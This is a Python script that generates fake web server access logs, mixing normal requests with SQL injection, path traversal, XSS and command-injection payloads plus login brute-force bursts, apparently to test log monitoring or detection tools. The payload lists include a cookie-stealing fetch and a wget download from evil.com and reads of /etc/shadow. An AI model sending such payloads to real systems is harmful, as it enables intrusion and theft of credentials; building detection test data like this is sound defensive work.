#!/usr/bin/env python3
import random
import sys
import time
from datetime import datetime, timezone

OUTPUT = sys.argv[1] if len(sys.argv) > 1 else "access.log"
_CLEAN_IPS = [
    f"10.0.{b}.{h}"
    for b in range(4)
    for h in random.sample(range(2,254),8)
]

_ATTACK_IPS = [
    "185.220.101.47",
    "45.33.32.156",
    "198.199.85.100",
    "91.108.4.1",
    "103.21.244.0",
    "194.165.16.11",
    "167.248.133.50",
]

_CLEAN_PATHS = [
    "/",
    "/index.html",
    "/about",
    "/contact",
    "/login",
    "/logout",
    "/dashboard",
    "/profile",
    "/settings",
    "/api/users",
    "/api/products",
    "/api/health",
    "/static/css/main.css",
    "/static/js/bundle.js",
    "/favicon.ico",
    "/robots.txt",
    "/sitemap.xml",
    "/search?q=shoes",
    "/search?q=laptop+stand",
    "/products?category=electronics&page=2",
]

_SQLI_PATHS = [
    "/search?q=1' UNION SELECT username,password FROM users--",
    "/login?user=admin'--&pass=anything",
    "/api/data?id=1 OR 1=1",
    "/products?sort=name; DROP TABLE products--",
    "/user?id=1' UNION SELECT null,table_name FROM information_schema.tables--",
    "/api/v1/items?filter=1' OR '1'='1",
    "/report?date=2024-01-01' AND SLEEP(5)--",
    "/search?q='; EXEC xp_cmdshell('whoami')--",
    "/login?user=1' UNION SELECT 1,2,3--&pass=x",
    "/api/search?q=test' BENCHMARK(5000000,MD5(1))--",
]

_TRAVERSAL_PATHS = [
    "/download?file=../../../etc/passwd",
    "/view?path=../../etc/shadow",
    "/static/../../../etc/passwd",
    "/files/../../../../proc/self/environ",
    "/%2e%2e/%2e%2e/%2e%2e/etc/passwd",
    "/assets/%252e%252e/%252e%252e/etc/shadow",
    "/img?src=../var/log/auth.log",
    "/export?template=../../etc/hosts",
    "/backup?file=..%2F..%2Fetc%2Fpasswd",
    "/api/file?path=/etc/passwd",
]

_XSS_PATHS = [
    "/search?q=<script>alert(document.cookie)</script>",
    "/comment?text=<img src=x onerror=alert(1)>",
    "/profile?name=<svg onload=fetch('https://evil.com/steal?c='+document.cookie)>",
    "/feedback?msg=javascript:alert('xss')",
    "/redirect?url=javascript:window.location='https://phishing.example'",
]

_CMDINJECT_PATHS = [
    "/api/ping?host=127.0.0.1;ls -la /etc",
    "/tools/lookup?domain=example.com|whoami",
    "/api/exec?cmd=`id`",
    "/util/dig?target=8.8.8.8$(cat /etc/shadow)",
    "/api/convert?input=test;wget http://evil.com/shell.sh -O /tmp/shell.sh",
]

_ALL_MALICIOUS = _SQLI_PATHS + _TRAVERSAL_PATHS + _XSS_PATHS + _CMDINJECT_PATHS

_CLEAN_STATUSES = [200,200,200,200,200,201,204,301,304,404]
_METHODS = ["GET","GET","GET","POST","PUT","DELETE"]

_USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.2 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64; rv:124.0) Gecko/20100101 Firefox/124.0",
    "curl/8.5.0",
    "python-requests/2.31.0",
    "Googlebot/2.1 (+http://www.google.com/bot.html)",
]


def _line(ip: str,method: str,path: str,status: int,size: int) -> str:
    ts = datetime.now(timezone.utc).strftime("%d/%b/%Y:%H:%M:%S +0000")
    ua = random.choice(_USER_AGENTS)
    return f'{ip} - - [{ts}] "{method} {path} HTTP/1.1" {status} {size} "-" "{ua}"\n'


def _write_normal(fh) -> None:
    ip = random.choice(_CLEAN_IPS)
    path = random.choice(_CLEAN_PATHS)
    method = random.choice(_METHODS)
    status = random.choice(_CLEAN_STATUSES)
    size = random.randint(512,12288)
    fh.write(_line(ip,method,path,status,size))


def _write_attack(fh) -> None:
    ip = random.choice(_ATTACK_IPS)
    path = random.choice(_ALL_MALICIOUS)
    status = random.choice([200,400,403,500])
    size = random.randint(128,2048)
    fh.write(_line(ip,random.choice(["GET","POST"]),path,status,size))


def _brute_force_burst(fh,ip: str) -> None:
    count = random.randint(7,14)
    print(f"  [burst] Brute-force from {ip} ({count} attempts)",flush=True)
    for _ in range(count):
        size = random.randint(200,600)
        fh.write(_line(ip,"POST","/login",401,size))
        fh.flush()
        time.sleep(random.uniform(0.05,0.25))


def main() -> None:
    print(f"[*] Writing to '{OUTPUT}' — Ctrl-C to stop.")
    print(f"    ~15 % malicious traffic  |  brute-force bursts every 15-30 s\n")

    next_burst = time.monotonic() + random.uniform(8,16)

    with open(OUTPUT,"a") as fh:
        try:
            while True:
                now = time.monotonic()

                if now >= next_burst:
                    _brute_force_burst(fh,random.choice(_ATTACK_IPS))
                    next_burst = time.monotonic() + random.uniform(15,30)
                    fh.flush()
                    continue

                if random.random() < 0.15:
                    _write_attack(fh)
                else:
                    _write_normal(fh)

                fh.flush()
                time.sleep(random.uniform(0.15,0.6))

        except KeyboardInterrupt:
            print("\n[*] Generator stopped.")


if __name__ == "__main__":
    main()
